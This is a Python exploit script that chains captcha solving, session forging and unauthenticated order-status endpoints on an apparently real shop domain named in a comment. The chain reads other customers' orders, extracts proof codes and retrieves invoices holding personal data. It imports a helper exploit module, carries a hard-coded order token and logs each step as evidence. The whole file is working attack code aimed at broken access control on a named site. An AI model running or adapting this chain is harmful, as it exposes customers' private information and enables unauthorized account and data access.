#!/usr/bin/env python3
# gptteam.top 全链：邮箱 -> 验证码 -> lookup_pass -> 他人订单 -> proof_code -> verify -> 发票PII
import sys, os, json, time, base64, re
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import gpt_exploit as G

OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "chain_evidence.jsonl")
def log(o):
    with open(OUT, "a") as f: f.write(json.dumps(o, ensure_ascii=False) + "\n")
    print(json.dumps(o, ensure_ascii=False)[:2000], flush=True)

def jbody(b):
    try: return json.loads(b)
    except Exception: return b.decode("utf8", "ignore")[:600]

TARGET = sys.argv[1] if len(sys.argv) > 1 else "test123@example.com"
TOKEN  = sys.argv[2] if len(sys.argv) > 2 else "L5ryaQHT2mrikwadP2vk3ObZNzgikkIY"
OTHER_ORDER = int(sys.argv[3]) if len(sys.argv) > 3 else 24

def main():
    c, h, b = G.req("/shop/my-orders?email=" + TARGET)
    log({"step": "0_baseline_no_cookie", "url": "/shop/my-orders?email=" + TARGET, "http": c, "body": jbody(b)})

    ck, chk, meta = G.solve_once(TARGET)
    if not ck:
        log({"step": "1_fail", "reason": "captcha_solve_failed"}); return
    seg = ck.split(".")[0]
    payload = json.loads(base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4)))
    log({"step": "1_pass_issued", "email": TARGET, "answer": meta["answer"], "token": meta["token"],
         "session": "session=" + ck, "payload": payload, "check": chk})
    cookie = "session=" + ck

    c, h, b = G.req("/shop/my-orders?email=" + TARGET, cookie=cookie)
    log({"step": "2_read_victim_orders", "email": TARGET, "http": c, "body": jbody(b)})

    c, h, b = G.req("/shop/my-orders?email=control-other@example.com", cookie=cookie)
    log({"step": "3_cross_email_control", "http": c, "body": jbody(b)})

    for oid in (76, OTHER_ORDER):
        c, h, b = G.req("/shop/invoices/%d" % oid, cookie=cookie)
        log({"step": "4_ownership_oracle", "order_id": oid, "http": c, "body": jbody(b)})

    c, h, b = G.req("/shop/orders/%s/status" % TOKEN)
    st = jbody(b); log({"step": "5_status_no_auth", "token": TOKEN, "http": c, "body": st})
    proof = oid = None
    if isinstance(st, dict):
        proof = (st.get("order") or {}).get("proof_code") or st.get("proof_code")
        oid = (st.get("order") or {}).get("order_id") or st.get("order_id")
    if oid is None:
        c2, h2, b2 = G.req("/shop/orders/%s/invoice" % TOKEN)
        inv = jbody(b2); log({"step": "5b_token_invoice_no_auth", "token": TOKEN, "http": c2, "body": inv})
        if isinstance(inv, dict): oid = inv.get("order_id")
    if not proof or not oid:
        log({"step": "5_fail", "reason": "no_proof_or_order_id"}); return

    c, h, b = G.req("/shop/orders/verify", {"order_id": oid, "proof": proof}, cookie=cookie)
    log({"step": "6_verify_proof", "order_id": oid, "proof": proof, "http": c, "body": jbody(b)})
    m = re.search(r"session=([^;]+)", (h.get("Set-Cookie", "") if h else ""))
    if m: cookie = "session=" + m.group(1)

    c, h, b = G.req("/shop/invoices/%d" % oid, cookie=cookie)
    log({"step": "7_invoice_pii", "order_id": oid, "http": c, "body": jbody(b)})

if __name__ == "__main__":
    main()